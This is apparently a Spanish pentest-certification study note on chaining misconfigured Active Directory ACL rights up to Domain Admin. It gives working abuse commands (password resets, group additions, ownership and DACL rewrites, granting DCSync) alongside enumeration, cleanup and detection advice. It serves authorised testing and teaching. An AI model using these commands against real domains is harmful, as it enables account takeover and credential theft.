---
titulo: "Cadena de abuso de ACL en Active Directory: de un usuario cualquiera a Domain Admin"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Escalada de privilegios
fecha: 2026-12-30
resumen: "Cómo encadenar permisos mal configurados (ACEs) en Active Directory —GenericAll, GenericWrite, ForceChangePassword, WriteOwner, WriteDACL— para pivotar de usuario en usuario hasta Domain Admin. Qué hace cada derecho, cómo abusarlo, enumeración, limpieza y defensa."
tags: [Active Directory, ACL, Escalada de privilegios, BloodHound]
---


En Active Directory, cada objeto (un usuario, un grupo, un equipo, el propio dominio) lleva una **DACL**: una lista de **ACEs** que dicen quién puede hacer qué sobre él. Cuando una de esas ACEs está mal puesta —un usuario de soporte con `GenericAll` sobre otra cuenta, un grupo con `WriteDACL` sobre el dominio— deja de ser un permiso y se convierte en un **camino de ataque** que ningún escáner de vulnerabilidades ve.

Y rara vez viene solo. Lo habitual es **encadenarlas**: controlas A, A controla a B, B pertenece a un grupo con derechos sobre C… y así, saltando de identidad en identidad, hasta Domain Admin. Esa es la mecánica que **BloodHound** dibuja como aristas y la que este artículo recorre derecho a derecho.

## Por qué se encadenan

El truco mental es simple: **cada ACE que abusas te da una identidad nueva**, y esa identidad tiene sus propios permisos. Reseteas la contraseña de un usuario → ahora eres él → miras qué controla él → abusas del siguiente ACE. La clave no es memorizar comandos, sino **seguir el hilo**: partir del usuario que controlas y preguntar "¿sobre quién tengo algo?", una y otra vez.

## Las ACEs abusables, una a una

Para los ejemplos uso nombres genéricos: `dominio.local`, el usuario que controlas `<usuario>` y la víctima `<objetivo>`.

**ForceChangePassword** (también lo dan `GenericAll` y `AllExtendedRights`) · *resetear la contraseña sin saber la actual* → te autenticas como la víctima.
```bash
# Linux
net rpc password <objetivo> '<nueva>' -U dominio.local/<usuario> -S 10.10.10.10
```
```powershell
# Windows (PowerView / módulo AD)
Set-DomainUserPassword -Identity <objetivo> -AccountPassword (ConvertTo-SecureString '<nueva>' -AsPlainText -Force)
```
> ⚠️ Resetear es **ruidoso e irreversible** para el usuario legítimo: avísalo y apúntalo en el informe.

**GenericWrite / WriteProperty(servicePrincipalName) / Validated-SPN (sobre un usuario)** · *escribir su SPN* → lo vuelves kerberoasteable sin tocar su contraseña, pides el TGS y lo crackeas offline. Es el **Kerberoasting dirigido** → a fondo en [Targeted Kerberoasting (WriteSPN)](/blog/targeted-kerberoasting-writespn/).

**GenericWrite / GenericAll / Self / AddMember (sobre un grupo)** · *editar la membresía* → te metes y heredas lo que el grupo tenga.
```bash
# Linux (net no vale para Self-Membership; usa bloodyAD/LDAP)
net rpc group addmem '<grupo>' <usuario> -U dominio.local/<usuario> -S 10.10.10.10
bloodyAD -u <usuario> -p '<contraseña>' -d dominio.local --host 10.10.10.10 add groupMember '<grupo>' <usuario>
```
```powershell
Add-DomainGroupMember -Identity '<grupo>' -Members '<usuario>'
```

**WriteOwner** · *hacerte dueño del objeto*; el dueño tiene implícito `WriteDacl`, así que es el primer paso para reescribir su DACL.
```bash
impacket-owneredit -action write -new-owner <usuario> -target <objetivo> -dc-ip 10.10.10.10 dominio.local/<usuario>:'<contraseña>'
```
```powershell
Set-DomainObjectOwner -Identity <objetivo> -OwnerIdentity <usuario>
```

**WriteDACL** · *escribir la propia DACL del objeto* → te concedes el ACE que quieras. Sobre el **dominio**, el premio es **DCSync**.
```bash
impacket-dacledit -action write -rights DCSync -principal <usuario> -target-dn 'DC=dominio,DC=local' -dc-ip 10.10.10.10 dominio.local/<usuario>:'<contraseña>'
```
```powershell
Add-DomainObjectAcl -TargetIdentity $(Get-DomainSID) -PrincipalIdentity <usuario> -Rights DCSync
```

**GenericAll** · control total = cualquiera de los anteriores según el objeto. Sobre un **equipo con LAPS**, además, te deja leer su contraseña de admin local (`ms-mcs-AdmPwd`).

**AllExtendedRights** · engloba los derechos extendidos: resetear contraseña, leer LAPS/gMSA y —si es sobre el dominio— los dos derechos de replicación que forman **DCSync**.

## Seguir la cadena

Puesto todo junto, una cadena típica se lee así:

> `<usuario>` tiene **GenericAll** sobre A → reseteo A → A tiene **ForceChangePassword** sobre B → reseteo B → B está en un grupo con **GenericWrite** sobre C → le pongo un SPN y kerberoasteo C → C tiene **WriteDACL** sobre el dominio → me concedo **DCSync** → vuelco los hashes.

Dos combinaciones que salen mucho:

- **WriteOwner → WriteDACL → GenericAll**: te haces dueño, te concedes control total y ya abusas de lo que toque.
- **Cualquier cosa → DCSync**: el final de la mayoría de las cadenas es llegar a un objeto con derechos de replicación sobre el dominio.

## Enumeración

- **BloodHound** es lo más rápido: nodo de tu usuario → *Node Info → Outbound Object Control*, y *Shortest Paths to Domain Admins*. Click derecho en cada arista → **Help** te da el comando de abuso y el opsec.
- **PowerView** (Windows): `Get-DomainObjectAcl -ResolveGUIDs -Identity <objetivo> | ?{$_.SecurityIdentifier -eq <tu-SID>}`; `Find-InterestingDomainAcl -ResolveGUIDs` suelta todos los ACEs no estándar.
- **dacledit.py** (Linux): `impacket-dacledit -action read -principal <usuario> -target <objetivo> -dc-ip 10.10.10.10 dominio.local/<usuario>:'<contraseña>'`.

## Limpieza

Encadenar ACLs deja rastro y, a veces, daño. Al terminar:

- **Contraseñas reseteadas**: no se pueden "des-resetear". Apúntalas en el informe para que el cliente las restaure; es el cambio más disruptivo de todos.
- **ACEs que te concediste**: quítalos (`dacledit -action remove`, o `-action backup`/`restore` si guardaste la DACL original antes de tocarla).
- **Membresías añadidas**: sácate de los grupos (`Remove-DomainGroupMember` / `net rpc group delmem`).
- **SPN falsos**: bórralos (`Set-DomainObject -Clear serviceprincipalname`).

## Defensa y detección

- **Mínimo privilegio en las ACLs**: audita quién tiene `GenericAll`, `WriteDACL`, `WriteOwner` o los derechos de replicación sobre objetos sensibles (el dominio, grupos privilegiados, cuentas tier-0). La mayoría de estas cadenas nacen de una delegación "temporal" que nadie revisó.
- **Modelo de tiering**: que una cuenta de soporte no tenga ningún ACE sobre cuentas de administración.
- **Eventos a vigilar**: 4724 (reseteo de contraseña), 4728/4732 (alta en grupo de seguridad/local), 5136 sobre `nTSecurityDescriptor` (cambio de DACL) y 4738 / cambios en `servicePrincipalName`. BloodHound, además, se puede correr **en modo defensivo** para encontrar estas rutas antes que el atacante.

## Referencias

- Will Schroeder (harmj0y): [An ACE Up the Sleeve: Designing Active Directory DACL Backdoors](https://www.specterops.io/assets/resources/an_ace_up_the_sleeve.pdf).
- The Hacker Recipes: [Abuse of ACEs/ACLs](https://www.thehacker.recipes/ad/movement/dacl).
- SpecterOps: [BloodHound](https://github.com/SpecterOps/BloodHound) y su documentación de aristas.
- HTB Academy: módulo [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks).
